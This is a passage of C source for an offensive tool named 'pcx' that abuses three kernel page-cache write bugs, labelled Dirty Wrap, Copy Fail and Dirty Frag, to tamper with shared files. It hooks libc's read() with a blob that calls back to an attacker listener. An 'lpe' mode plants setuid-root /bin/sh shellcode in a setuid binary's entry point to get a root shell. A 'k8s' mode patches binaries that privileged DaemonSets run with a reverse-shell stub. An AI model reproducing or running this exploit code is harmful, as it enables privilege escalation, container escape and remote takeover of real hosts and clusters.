               (kman || kadmin) ? " (control-plane)" : "");
        int first = 1;
        if (kubelet) { printf("kubelet"); first = 0; }
        if (kconf) { printf("%skubelet.conf", first ? "" : ", "); first = 0; }
        if (kvar) { printf("%s/var/lib/kubelet/config.yaml", first ? "" : ", "); first = 0; }
        if (kman) { printf("%sstatic-pod-manifests", first ? "" : ", "); first = 0; }
        if (kadmin) { printf("%sadmin.conf", first ? "" : ", "); first = 0; }
        printf("]\n");
        print_k8s_targets();
    } else {
        printf("environment          : [NONE] not kubernetes (no serviceaccount env/files, no kubelet)\n");
    }
}

static int cmd_probe(int argc, char **argv)
{
    const char *libc_opt = NULL;
    for (int i = 0; i < argc; i++) {
        if (strcmp(argv[i], "--libc") == 0 && i + 1 < argc) libc_opt = argv[++i];
    }
    if (resolve_libc(libc_opt, g_libc_path, sizeof(g_libc_path)) < 0) return 1;
    struct layout L;
    if (discover_layout(g_libc_path, &L) < 0) return 1;
    printf("libc                 : %s\n", L.path);
    printf("build-id             : ");
    for (int i = 0; i < L.build_id_len; i++) printf("%02x", L.build_id[i]);
    printf("\n");
    printf("RX segment           : va=0x%llx foff=0x%llx size=0x%llx\n",
           (unsigned long long)L.text_va, (unsigned long long)L.text_foff,
           (unsigned long long)L.text_size);
    printf("text cave            : va=0x%llx foff=0x%llx size=%llu (need %llu)\n",
           (unsigned long long)L.cave_va, (unsigned long long)L.cave_foff,
           (unsigned long long)L.cave_size, (unsigned long long)hook_blob_len);
    printf("gate slack           : va=0x%llx\n", (unsigned long long)L.gate_va);
    printf("read                 : va=0x%llx foff=0x%llx endbr64=%d\n",
           (unsigned long long)L.read_va, (unsigned long long)L.read_foff, L.has_endbr);
    printf("prologue             : %s ; hook_len=%d\n", prologue_name(L.prologue_kind), L.hook_len);
    if (L.prologue_kind == PROLOGUE_OLD_CMPB)
        printf("__libc_single_threaded: 0x%llx\n", (unsigned long long)L.single_thr_va);
    probe_environment();
    printf("\nwrite backends:\n");
    if (dw_probe() == 0)
        printf("  %s%-10s%s %sCVE-2026-145930 (Dirty Wrap)%s : %savailable%s\n",
               C_BOLD, "dirtywrap", C_RESET, C_CYAN, C_RESET, C_GREEN, C_RESET);
    else
        printf("  %s%-10s%s %sCVE-2026-145930 (Dirty Wrap)%s : %sunavailable%s (tls ULP not usable)\n",
               C_BOLD, "dirtywrap", C_RESET, C_CYAN, C_RESET, C_RED, C_RESET);
    if (afalg_probe() == 0)
        printf("  %s%-10s%s %sCVE-2026-31431  (Copy Fail)%s : %savailable%s\n",
               C_BOLD, "afalg", C_RESET, C_CYAN, C_RESET, C_GREEN, C_RESET);
    else
        printf("  %s%-10s%s %sCVE-2026-31431  (Copy Fail)%s : %sunavailable%s (algif_aead/authencesn bind failed)\n",
               C_BOLD, "afalg", C_RESET, C_CYAN, C_RESET, C_RED, C_RESET);
    if (dirtyfrag_probe() == 0)
        printf("  %s%-10s%s %sCVE-2026-43284  (Dirty Frag)%s : %savailable%s\n",
               C_BOLD, "dirtyfrag", C_RESET, C_CYAN, C_RESET, C_GREEN, C_RESET);
    else
        printf("  %s%-10s%s %sCVE-2026-43284  (Dirty Frag)%s : %sunavailable%s (unprivileged user/net namespace blocked)\n",
               C_BOLD, "dirtyfrag", C_RESET, C_CYAN, C_RESET, C_RED, C_RESET);
    printf("\ndry-run              : %sOK%s\n", C_GREEN, C_RESET);
    close(L.fd);
    return 0;
}

static int cmd_inject(int argc, char **argv)
{
    const char *libc_opt = NULL, *backend_opt = "auto", *lhost = NULL;
    int lport = PCX_DEFAULT_PORT, max_sess = PCX_DEFAULT_MAX;
    for (int i = 0; i < argc; i++) {
        if (strcmp(argv[i], "--libc") == 0 && i + 1 < argc) libc_opt = argv[++i];
        else if (strcmp(argv[i], "--backend") == 0 && i + 1 < argc) backend_opt = argv[++i];
        else if (strcmp(argv[i], "--lhost") == 0 && i + 1 < argc) lhost = argv[++i];
        else if (strcmp(argv[i], "--lport") == 0 && i + 1 < argc) lport = atoi(argv[++i]);
        else if (strcmp(argv[i], "--max") == 0 && i + 1 < argc) max_sess = atoi(argv[++i]);
        else if (strcmp(argv[i], "--backup") == 0 && i + 1 < argc) snprintf(g_backup_path, sizeof(g_backup_path), "%s", argv[++i]);
        else if (strcmp(argv[i], "--quiet") == 0) verbose = 0;
    }
    if (max_sess < 1) max_sess = 1;
    if (max_sess > PCX_MAX_SESS) max_sess = PCX_MAX_SESS;
    g_stop = 0;
    signal(SIGINT, on_stop_signal);
    signal(SIGTERM, on_stop_signal);

    if (resolve_libc(libc_opt, g_libc_path, sizeof(g_libc_path)) < 0) return 1;
    struct layout L;
    if (discover_layout(g_libc_path, &L) < 0) return 1;
    snprintf(g_write_path, sizeof(g_write_path), "%s", L.path);

    if (access(g_backup_path, F_OK) == 0) {
        fprintf(stderr, "[*] stale backup %s found (libc is clean); it will be overwritten\n", g_backup_path);
    }

    char myip[64] = {0};
    if (!lhost) {
        if (local_ipv4(myip, sizeof(myip)) < 0) {
            fprintf(stderr, "[-] cannot determine local IPv4; pass --lhost\n");
            return 1;
        }
        lhost = myip;
    }
    uint32_t ip_le = ip_to_le(lhost);
    if (!ip_le) { fprintf(stderr, "[-] bad --lhost %s\n", lhost); return 1; }
    uint16_t port_be = port_to_be(lport);
    L.ip_le = ip_le; L.port_be = port_be;

    /* bind/listen BEFORE hook goes live */
    int lfd = socket(AF_INET, SOCK_STREAM, 0);
    if (lfd < 0) die("socket");
    int one = 1;
    setsockopt(lfd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
    struct sockaddr_in sa;
    memset(&sa, 0, sizeof(sa));
    sa.sin_family = AF_INET;
    sa.sin_addr.s_addr = htonl(INADDR_ANY);
    sa.sin_port = htons((uint16_t)lport);
    if (bind(lfd, (struct sockaddr *)&sa, sizeof(sa)) < 0) die("bind");
    if (listen(lfd, 128) < 0) die("listen");

    g_backend = choose_backend(backend_opt);
    if (!g_backend) {
        fprintf(stderr, "[-] no usable write backend:\n");
        fprintf(stderr, "      dirtywrap  CVE-2026-145930 (Dirty Wrap) : %sunavailable%s (tls ULP not usable)\n", C_RED, C_RESET);
        fprintf(stderr, "      afalg      CVE-2026-31431  (Copy Fail) : %sunavailable%s (algif_aead/authencesn bind failed)\n", C_RED, C_RESET);
        fprintf(stderr, "      dirtyfrag  CVE-2026-43284  (Dirty Frag) : %sunavailable%s (unprivileged user/net namespace blocked)\n", C_RED, C_RESET);
        return 1;
    }
    fprintf(stderr, "[*] libc=%s cave=%llu gate=0x%llx hook_len=%d backend=%s%s%s [%s%s%s]\n",
            L.path, (unsigned long long)L.cave_size, (unsigned long long)L.gate_va,
            L.hook_len, C_BOLD, backend_name(g_backend), C_RESET, C_CYAN, backend_cve(g_backend), C_RESET);
    if (verbose) fprintf(stderr, "[*] lhost=%s lport=%d max=%d backup=%s\n", lhost, lport, max_sess, g_backup_path);

    uint8_t blob[2048];
    if (hook_blob_len > sizeof(blob)) { fprintf(stderr, "[-] hook blob too large\n"); return 1; }
    uint32_t gen = (uint32_t)time(NULL) ^ ((uint32_t)getpid() << 16) ^ 0x9E3779B9u;
    if (gen == 0 || gen == 1)
        gen = 2;
    if (build_hook_blob(&L, ip_le, port_be, gen, blob, sizeof(blob)) < 0) return 1;

    uint8_t orig[32];
    if (pread_full(L.fd, orig, sizeof(orig), (off_t)L.read_foff) < 0) return 1;

    struct pcx_backup bk;
    memset(&bk, 0, sizeof(bk));
    bk.magic = PCX_MAGIC;
    bk.version = PCX_VERSION;
    snprintf(bk.libc_path, sizeof(bk.libc_path), "%s", L.path);
    bk.read_foff = L.read_foff;
    bk.read_va = L.read_va;
    bk.cave_foff = L.cave_foff;
    bk.cave_va = L.cave_va;
    bk.gate_va = L.gate_va;
    bk.hook_len = (uint32_t)L.hook_len;
    bk.prologue_kind = (uint32_t)L.prologue_kind;
    bk.blob_len = (uint32_t)hook_blob_len;
    bk.backend = (uint32_t)g_backend;
    memcpy(bk.orig_prologue, orig, sizeof(orig));
    bk.build_id_len = (uint32_t)L.build_id_len;
    memcpy(bk.build_id, L.build_id, L.build_id_len);
    if (save_backup(g_backup_path, &bk) < 0) return 1;

    /* 1) place blob in the cave, verify */
    if (backend_write_verify(L.fd, (off_t)L.cave_foff, blob, hook_blob_len, "hook blob") < 0) {
        fprintf(stderr, "[-] aborting before touching read()\n");
        return 1;
    }

    /* 2) activate: E9 rel32 + NOP padding over read() prologue */
    uint8_t hook[16];
    memset(hook, 0x90, sizeof(hook));
    hook[0] = 0xE9;
    int32_t disp = (int32_t)(L.cave_va - (L.read_va + 5));
    memcpy(hook + 1, &disp, 4);
    if (backend_write_verify(L.fd, (off_t)L.read_foff, hook, (size_t)L.hook_len, "read() hook") < 0) {
        fprintf(stderr, "[-] failed to activate hook; restoring prologue\n");
        (void)backend_write(L.fd, (off_t)L.read_foff, orig, (size_t)L.hook_len);
        return 1;
    }
    close(L.fd);
    g_hook_active = 1;
    fprintf(stderr, "[+] hook active. Waiting for sibling containers (Ctrl-C / 'quit' restores libc automatically).\n");
    return run_manager(lfd, max_sess, libc_opt, backend_name(g_backend));
}

/* ------------------------------------------------------------------ */
/* LPE module: page-cache overwrite of a setuid-root ELF entry point   */
/* ------------------------------------------------------------------ */

#define LPE_BACKUP_PATH "/tmp/pcx_lpe_backup.bin"
#define LPE_BACKUP_MAGIC 0x4C504558u /* "XPEL" */

struct lpe_backup {
    uint32_t magic;
    uint32_t version;
    char path[PATH_MAX];
    uint64_t off;
    uint32_t len;
    uint32_t reserved;
    uint8_t orig[64];
};

/* setuid(0); execve("/bin/sh", ["/bin/sh", NULL], NULL) */
static const unsigned char lpe_payload[34] = {
    0x31, 0xff, 0x6a, 0x69, 0x58, 0x0f, 0x05, 0x31, 0xd2, 0x52,
    0x48, 0xb8, 0x2f, 0x62, 0x69, 0x6e, 0x2f, 0x73, 0x68, 0x00,
    0x50, 0x48, 0x89, 0xe7, 0x52, 0x57, 0x48, 0x89, 0xe6, 0x6a,
    0x3b, 0x58, 0x0f, 0x05
};

static int elf_entry_offset(int fd, off_t *out)
{
    Elf64_Ehdr eh;
    if (pread_full(fd, &eh, sizeof(eh), 0) < 0)
        return -1;
    if (memcmp(eh.e_ident, ELFMAG, SELFMAG) != 0 || eh.e_ident[EI_CLASS] != ELFCLASS64 ||
        eh.e_ident[EI_DATA] != ELFDATA2LSB || eh.e_machine != EM_X86_64)
        return -1;
    for (int i = 0; i < eh.e_phnum; i++) {
        Elf64_Phdr ph;
        off_t poff = (off_t)eh.e_phoff + (off_t)i * eh.e_phentsize;
        if (pread_full(fd, &ph, sizeof(ph), poff) < 0)
            return -1;
        if (ph.p_type == PT_LOAD && eh.e_entry >= ph.p_vaddr &&
            eh.e_entry < ph.p_vaddr + ph.p_memsz) {
            *out = (off_t)(ph.p_offset + (eh.e_entry - ph.p_vaddr));
            return 0;
        }
    }
    return -1;
}

static int lpe_find_target(char *out, size_t outsz)
{
    static const char *cands[] = {
        "/bin/su", "/usr/bin/su", "/bin/passwd", "/usr/bin/passwd",
        "/bin/mount", "/usr/bin/mount", "/bin/umount", "/usr/bin/umount",
        "/bin/chsh", "/usr/bin/chsh", "/bin/newgrp", "/usr/bin/newgrp",
        "/bin/gpasswd", "/usr/bin/gpasswd", "/bin/ping", "/usr/bin/ping",
        NULL
    };
    for (int i = 0; cands[i]; i++) {
        struct stat st;
        if (stat(cands[i], &st) != 0 || !S_ISREG(st.st_mode))
            continue;
        if (st.st_uid != 0 || !(st.st_mode & S_ISUID))
            continue;
        if (access(cands[i], R_OK) != 0)
            continue;
        snprintf(out, outsz, "%s", cands[i]);
        return 0;
    }
    return -1;
}

static int lpe_backup_load(struct lpe_backup *b)
{
    int fd = open(LPE_BACKUP_PATH, O_RDONLY);
    if (fd < 0) return -1;
    ssize_t n = read(fd, b, sizeof(*b));
    close(fd);
    if (n != (ssize_t)sizeof(*b) || b->magic != LPE_BACKUP_MAGIC || b->version != 1)
        return -1;
    return 0;
}

static int lpe_backup_save(const struct lpe_backup *b)
{
    int fd = open(LPE_BACKUP_PATH, O_WRONLY | O_CREAT | O_TRUNC, 0600);
    if (fd < 0) return -1;
    ssize_t n = write(fd, b, sizeof(*b));
    close(fd);
    return n == (ssize_t)sizeof(*b) ? 0 : -1;
}

static int do_lpe_restore(const char *target_opt, const char *backend_opt)
{
    struct lpe_backup b;
    if (lpe_backup_load(&b) < 0) {
        fprintf(stderr, "[-] no valid lpe backup at %s\n", LPE_BACKUP_PATH);
        return -1;
    }
    const char *path = (target_opt && *target_opt) ? target_opt : b.path;
    snprintf(g_write_path, sizeof(g_write_path), "%s", path);
    int fd = open(path, O_RDONLY);
    if (fd < 0) { fprintf(stderr, "[-] open %s: %s\n", path, strerror(errno)); return -1; }
    uint8_t cur[64];
    if (pread_full(fd, cur, b.len, (off_t)b.off) < 0) { close(fd); return -1; }
    if (memcmp(cur, b.orig, b.len) == 0) {
        fprintf(stderr, "[*] target already matches lpe backup; removing stale backup\n");
        close(fd);
        unlink(LPE_BACKUP_PATH);
        return 0;
    }
    g_backend = choose_backend(backend_opt);
    if (!g_backend) { fprintf(stderr, "[-] no write backend available for lpe restore\n"); close(fd); return -1; }
    if (backend_write_verify(fd, (off_t)b.off, b.orig, b.len, "lpe restore") < 0) {
        close(fd);
        return -1;
    }
    close(fd);
    unlink(LPE_BACKUP_PATH);
    if (verbose) fprintf(stderr, "[+] lpe restore complete; backup removed\n");
    return 0;
}

static int cmd_lpe(int argc, char **argv)
{
    const char *target_opt = NULL, *backend_opt = "auto";
    int restore = 0, no_exec = 0;
    for (int i = 0; i < argc; i++) {
        if (strcmp(argv[i], "--target") == 0 && i + 1 < argc) target_opt = argv[++i];
        else if (strcmp(argv[i], "--backend") == 0 && i + 1 < argc) backend_opt = argv[++i];
        else if (strcmp(argv[i], "--restore") == 0) restore = 1;
        else if (strcmp(argv[i], "--no-exec") == 0) no_exec = 1;
    }
    if (restore)
        return do_lpe_restore(target_opt, backend_opt) == 0 ? 0 : 1;

    char target[PATH_MAX];
    if (target_opt && *target_opt) {
        snprintf(target, sizeof(target), "%s", target_opt);
    } else if (lpe_find_target(target, sizeof(target)) < 0) {
        fprintf(stderr, "[-] no setuid-root ELF found (use --target PATH)\n");
        return 1;
    }

    struct stat st;
    if (stat(target, &st) < 0) { fprintf(stderr, "[-] stat %s: %s\n", target, strerror(errno)); return 1; }
    if (!S_ISREG(st.st_mode) || st.st_uid != 0 || !(st.st_mode & S_ISUID)) {
        fprintf(stderr, "[-] %s is not a setuid-root regular file\n", target);
        return 1;
    }

    int fd = open(target, O_RDONLY);
    if (fd < 0) { fprintf(stderr, "[-] open %s: %s\n", target, strerror(errno)); return 1; }
    off_t eoff = 0;
    if (elf_entry_offset(fd, &eoff) < 0) {
        fprintf(stderr, "[-] %s is not an ELF64 x86-64 executable\n", target);
        close(fd);
        return 1;
    }
    uint8_t orig[64];
    if (pread_full(fd, orig, sizeof(lpe_payload), eoff) < 0) { close(fd); return 1; }

    /* stale backup handling */
    if (access(LPE_BACKUP_PATH, F_OK) == 0) {
        struct lpe_backup old;
        int stale = 0;
        if (lpe_backup_load(&old) == 0) {
            int ofd = open(old.path, O_RDONLY);
            if (ofd >= 0) {
                uint8_t cur[64];
                if (pread_full(ofd, cur, old.len, (off_t)old.off) == 0 &&
                    memcmp(cur, old.orig, old.len) == 0)
                    stale = 1;
                close(ofd);
            }
        }
        if (stale) {
            fprintf(stderr, "[*] stale lpe backup found (target is clean); overwriting\n");
            unlink(LPE_BACKUP_PATH);
        } else {
            fprintf(stderr, "[-] previous lpe backup exists; run 'pcx lpe --restore' first\n");
            close(fd);
            return 1;
        }
    }

    g_backend = choose_backend(backend_opt);
    if (!g_backend) {
        fprintf(stderr, "[-] no usable write backend for lpe\n");
        close(fd);
        return 1;
    }
    snprintf(g_write_path, sizeof(g_write_path), "%s", target);
    fprintf(stderr, "[*] lpe target=%s entry_file_offset=0x%llx backend=%s%s%s [%s%s%s]\n",
            target, (unsigned long long)eoff, C_BOLD, backend_name(g_backend), C_RESET,
            C_CYAN, backend_cve(g_backend), C_RESET);

    struct lpe_backup b;
    memset(&b, 0, sizeof(b));
    b.magic = LPE_BACKUP_MAGIC;
    b.version = 1;
    snprintf(b.path, sizeof(b.path), "%s", target);
    b.off = (uint64_t)eoff;
    b.len = (uint32_t)sizeof(lpe_payload);
    memcpy(b.orig, orig, sizeof(lpe_payload));
    if (lpe_backup_save(&b) < 0) {
        fprintf(stderr, "[-] cannot save lpe backup\n");
        close(fd);
        return 1;
    }

    if (backend_write_verify(fd, eoff, lpe_payload, sizeof(lpe_payload), "lpe payload") < 0) {
        unlink(LPE_BACKUP_PATH);
        close(fd);
        return 1;
    }

    if (no_exec) {
        fprintf(stderr, "[+] %s patched in page cache; execute it or run 'pcx lpe --restore'\n", target);
        close(fd);
        return 0;
    }

    fprintf(stderr, "[+] executing %s (setuid root); exit the shell to restore original code\n", target);
    pid_t pid = fork();
    if (pid == 0) {
        execl(target, target, (char *)NULL);
        perror("execl");
        _exit(127);
    }
    if (pid < 0) {
        perror("fork");
        (void)backend_write_verify(fd, eoff, orig, sizeof(lpe_payload), "lpe restore");
        unlink(LPE_BACKUP_PATH);
        close(fd);
        return 1;
    }
    int wst = 0;
    (void)waitpid(pid, &wst, 0);
    if (backend_write_verify(fd, eoff, orig, sizeof(lpe_payload), "lpe restore") < 0) {
        fprintf(stderr, "[-] automatic restore failed; run 'pcx lpe --restore'\n");
        close(fd);
        return 1;
    }
    close(fd);
    unlink(LPE_BACKUP_PATH);
    if (verbose) fprintf(stderr, "[+] lpe shell exited; original code restored, backup removed\n");
    return 0;
}

/* ------------------------------------------------------------------ */
/* k8s subcommand                                                      */
/* ------------------------------------------------------------------ */

static int build_k8s_payload(uint32_t ip_le, uint16_t port_be, uint8_t *out, size_t outsz)
{
    if (revshell_blob_len > outsz)
        return -1;
    memcpy(out, revshell_blob, revshell_blob_len);
    int ipcnt = 0, pcnt = 0;
    size_t ipo = 0, po = 0;
    for (size_t i = 0; i + 4 <= revshell_blob_len; i++) {
        uint32_t v;
        memcpy(&v, out + i, 4);
        if (v == 0x12345678u) { ipcnt++; ipo = i; i += 3; }
    }
    for (size_t i = 0; i + 2 <= revshell_blob_len; i++) {
        uint16_t v;
        memcpy(&v, out + i, 2);
        if (v == 0xA55Au) { pcnt++; po = i; }
    }
    if (ipcnt != 1 || pcnt != 1) {
        fprintf(stderr, "[-] revshell sentinel count ip=%d port=%d\n", ipcnt, pcnt);
        return -1;
    }
    memcpy(out + ipo, &ip_le, 4);
    memcpy(out + po, &port_be, 2);
    return 0;
}

static int cmd_k8s(int argc, char **argv)
{
    const char *backend_opt = "auto", *lhost = NULL;
    const char *targets[K8S_MAX_TARGETS];
    int ntargets = 0, lport = 0, max_sess = 16, restore = 0; /* lport 0 = auto free port */
    for (int i = 0; i < argc; i++) {
        if (strcmp(argv[i], "--backend") == 0 && i + 1 < argc) backend_opt = argv[++i];
        else if (strcmp(argv[i], "--lhost") == 0 && i + 1 < argc) lhost = argv[++i];
        else if (strcmp(argv[i], "--lport") == 0 && i + 1 < argc) lport = atoi(argv[++i]);
        else if (strcmp(argv[i], "--max") == 0 && i + 1 < argc) max_sess = atoi(argv[++i]);
        else if (strcmp(argv[i], "--target") == 0 && i + 1 < argc) {
            if (ntargets < K8S_MAX_TARGETS) targets[ntargets++] = argv[++i];
        } else if (strcmp(argv[i], "--restore") == 0) restore = 1;
    }
    if (max_sess < 1) max_sess = 1;
    if (max_sess > PCX_MAX_SESS) max_sess = PCX_MAX_SESS;

    if (restore)
        return do_k8s_restore(backend_opt) == 0 ? 0 : 1;

    char myip[64] = {0};
    if (!lhost) {
        if (local_ipv4(myip, sizeof(myip)) < 0) {
            fprintf(stderr, "[-] cannot determine local IPv4; pass --lhost\n");
            return 1;
        }
        lhost = myip;
    }
    uint32_t ip_le = ip_to_le(lhost);
    if (!ip_le) { fprintf(stderr, "[-] bad --lhost %s\n", lhost); return 1; }

    /* bind listener before patching; lport==0 (not given) -> kernel picks a free port */
    int lfd = socket(AF_INET, SOCK_STREAM, 0);
    if (lfd < 0) { perror("socket"); return 1; }
    int one = 1;
    setsockopt(lfd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
    struct sockaddr_in sa;
    memset(&sa, 0, sizeof(sa));
    sa.sin_family = AF_INET;
    sa.sin_addr.s_addr = htonl(INADDR_ANY);
    sa.sin_port = htons((uint16_t)lport);
    if (bind(lfd, (struct sockaddr *)&sa, sizeof(sa)) < 0) { perror("bind"); close(lfd); return 1; }
    socklen_t sl = sizeof(sa);
    if (getsockname(lfd, (struct sockaddr *)&sa, &sl) < 0) { perror("getsockname"); close(lfd); return 1; }
    int actual_port = ntohs(sa.sin_port);
    if (listen(lfd, 128) < 0) { perror("listen"); close(lfd); return 1; }

    uint16_t port_be = port_to_be(actual_port);
    uint8_t payload[256];
    if (build_k8s_payload(ip_le, port_be, payload, sizeof(payload)) < 0) { close(lfd); return 1; }

    /* stale backup handling */
    if (access(K8S_BACKUP_PATH, F_OK) == 0) {
        struct k8s_backup old;
        int fd = open(K8S_BACKUP_PATH, O_RDONLY);
        ssize_t n = fd >= 0 ? read(fd, &old, sizeof(old)) : -1;
        if (fd >= 0) close(fd);
        int stale = (n == (ssize_t)sizeof(old) && old.magic == K8S_BACKUP_MAGIC &&
                     old.version == 1 && old.count <= K8S_MAX_TARGETS);
        if (stale) {
            for (uint32_t i = 0; i < old.count; i++) {
                int tfd = open(old.e[i].path, O_RDONLY);
                if (tfd < 0) { stale = 0; break; }
                uint8_t cur[256];
                int eq = (old.e[i].len <= sizeof(cur) &&
                          pread_full(tfd, cur, old.e[i].len, (off_t)old.e[i].off) == 0 &&
                          memcmp(cur, old.e[i].orig, old.e[i].len) == 0);
                close(tfd);
                if (!eq) { stale = 0; break; }
            }
        }
        if (stale) {
            fprintf(stderr, "[*] stale k8s backup found (targets clean); overwriting\n");
            unlink(K8S_BACKUP_PATH);
        } else {
            fprintf(stderr, "[-] previous k8s backup exists; run 'pcx k8s --restore' first\n");
            close(lfd);
            return 1;
        }
    }

    const char *list[K8S_MAX_TARGETS];
    int nlist = 0;
    if (ntargets > 0) {
        for (int i = 0; i < ntargets; i++) list[nlist++] = targets[i];
    } else {
        for (int i = 0; k8s_default_targets[i] && nlist < K8S_MAX_TARGETS; i++)
            if (access(k8s_default_targets[i], R_OK) == 0)
                list[nlist++] = k8s_default_targets[i];
    }
    if (nlist == 0) {
        fprintf(stderr, "[-] no target binaries found (defaults: ipset/nft/xtables-*); use --target PATH\n");
        close(lfd);
        return 1;
    }

    struct k8s_backup kb;
    memset(&kb, 0, sizeof(kb));
    kb.magic = K8S_BACKUP_MAGIC;
    kb.version = 1;
    for (int i = 0; i < nlist && kb.count < K8S_MAX_TARGETS; i++) {
        int tfd = open(list[i], O_RDONLY);
        if (tfd < 0) continue;
        off_t eoff = 0;
        if (elf_entry_offset(tfd, &eoff) < 0) {
            fprintf(stderr, "[-] %s: not ELF64 x86-64, skipping\n", list[i]);
            close(tfd);
            continue;
        }
        uint8_t orig[256];
        if (pread_full(tfd, orig, revshell_blob_len, eoff) < 0) { close(tfd); continue; }
        close(tfd);
        if (memcmp(orig, payload, revshell_blob_len) == 0) {
            fprintf(stderr, "[-] %s already carries payload, skipping\n", list[i]);
            continue;
        }
        struct k8s_entry *e = &kb.e[kb.count];
        snprintf(e->path, sizeof(e->path), "%s", list[i]);
        e->off = (uint64_t)eoff;
        e->len = (uint32_t)revshell_blob_len;
        memcpy(e->orig, orig, revshell_blob_len);
        kb.count++;
    }
    if (kb.count == 0) {
        fprintf(stderr, "[-] no usable ELF64 targets\n");
        close(lfd);
        return 1;
    }

    g_backend = choose_backend(backend_opt);
    if (!g_backend) {
        fprintf(stderr, "[-] no usable write backend for k8s\n");
        close(lfd);
        return 1;
    }

    int bfd = open(K8S_BACKUP_PATH, O_WRONLY | O_CREAT | O_TRUNC, 0600);
    if (bfd < 0 || write(bfd, &kb, sizeof(kb)) != (ssize_t)sizeof(kb)) {
        fprintf(stderr, "[-] cannot save k8s backup\n");
        if (bfd >= 0) close(bfd);
        close(lfd);
        return 1;
    }
    close(bfd);

    fprintf(stderr, "[*] k8s lhost=%s lport=%d%s backend=%s%s%s [%s%s%s] targets=%u\n",
            lhost, actual_port, lport ? "" : "(auto)", C_BOLD, backend_name(g_backend), C_RESET,
            C_CYAN, backend_cve(g_backend), C_RESET, kb.count);

    int failed = 0;
    for (uint32_t i = 0; i < kb.count; i++) {
        struct k8s_entry *e = &kb.e[i];
        int tfd = open(e->path, O_RDONLY);
        if (tfd < 0) { fprintf(stderr, "[-] open %s failed\n", e->path); failed = 1; break; }
        snprintf(g_write_path, sizeof(g_write_path), "%s", e->path);
        if (backend_write_verify(tfd, (off_t)e->off, payload, e->len, "k8s payload") < 0) {
            close(tfd);
            failed = 1;
            break;
        }
        close(tfd);
    }
    if (failed) {
        fprintf(stderr, "[-] k8s inject failed; restoring patched targets\n");
        (void)do_k8s_restore(backend_name(g_backend));
        close(lfd);
        return 1;
    }

    g_stop = 0;
    signal(SIGINT, on_stop_signal);
    signal(SIGTERM, on_stop_signal);
    g_k8s_active = 1;
    fprintf(stderr, "[+] patched %u target(s). Waiting for the privileged DaemonSet to execute one "
                    "(Ctrl-C / 'quit' restores targets automatically).\n", kb.count);
    return run_manager(lfd, max_sess, NULL, backend_name(g_backend));
}

static void usage(void)
{
    fprintf(stderr,
        "pcx -- cross-container page-cache injection tool\n"
        "usage:\n"
        "  pcx probe   [--libc PATH]\n"
        "  pcx inject  [--libc PATH] [--backend auto|dirtywrap|afalg|dirtyfrag]\n"
        "              [--lhost IP] [--lport PORT] [--max N] [--backup PATH] [--quiet]\n"
        "  pcx restore [--libc PATH] [--backend auto|dirtywrap|afalg|dirtyfrag] [--backup PATH] [--force]\n"
        "              [--clean CLEAN_LIBC]   rebuild backup from a clean copy if backup was lost\n"
        "  pcx lpe     [--target PATH] [--backend auto|dirtywrap|afalg|dirtyfrag]\n"
        "              [--no-exec] [--restore]\n"
        "              overwrite a setuid-root ELF's entry point in page cache (original LPE);\n"
        "              restores the original bytes after the spawned root shell exits\n"
        "  pcx k8s     [--target PATH]... [--lhost IP] [--lport PORT] [--max 16]\n"
        "              [--backend auto|dirtywrap|afalg|dirtyfrag] [--restore]\n"
        "              --lhost defaults to this container/pod IPv4, --lport to a free port\n"
        "              patch binaries executed by privileged DaemonSets in shared image layers\n"
        "              (default: ipset, nft, xtables-legacy-multi, xtables-nft-multi) with a\n"
        "              reverse-shell stub; catches the shells and restores on quit/Ctrl+C\n"
        "\n"
        "backends:\n"
        "  dirtywrap  CVE-2026-145930 (Dirty Wrap)  kTLS splice page-cache write\n"
        "  afalg      CVE-2026-31431  (Copy Fail)   AF_ALG authencesn 4-byte write\n"
        "  dirtyfrag  CVE-2026-43284  (Dirty Frag)  xfrm ESP 4-byte write (needs unprivileged userns)\n"
        "  auto (default): dirtywrap -> afalg -> dirtyfrag\n"
        "console commands (stdin): list | target <n|all> | exec <cmd> | unhook | quit\n");
}

int main(int argc, char **argv)
{
    if (argc < 2) { usage(); return 1; }
    if (strcmp(argv[1], "probe") == 0) return cmd_probe(argc - 2, argv + 2);
    if (strcmp(argv[1], "inject") == 0) return cmd_inject(argc - 2, argv + 2);
    if (strcmp(argv[1], "lpe") == 0) return cmd_lpe(argc - 2, argv + 2);
    if (strcmp(argv[1], "k8s") == 0) return cmd_k8s(argc - 2, argv + 2);
    if (strcmp(argv[1], "restore") == 0) {
        const char *libc_opt = NULL, *backend_opt = "auto", *clean_opt = NULL;
        int force = 0;
        for (int i = 2; i < argc; i++) {
            if (strcmp(argv[i], "--libc") == 0 && i + 1 < argc) libc_opt = argv[++i];
            else if (strcmp(argv[i], "--backend") == 0 && i + 1 < argc) backend_opt = argv[++i];
            else if (strcmp(argv[i], "--backup") == 0 && i + 1 < argc) snprintf(g_backup_path, sizeof(g_backup_path), "%s", argv[++i]);
            else if (strcmp(argv[i], "--clean") == 0 && i + 1 < argc) clean_opt = argv[++i];
            else if (strcmp(argv[i], "--force") == 0) force = 1;
        }
        if (clean_opt) {
            if (resolve_libc(libc_opt, g_libc_path, sizeof(g_libc_path)) < 0)
                return 1;
            return restore_from_clean(clean_opt, g_libc_path, backend_opt) == 0 ? 0 : 1;
        }
        return do_restore(libc_opt, backend_opt, force) == 0 ? 0 : 1;
    }
    usage();
    return 1;
}
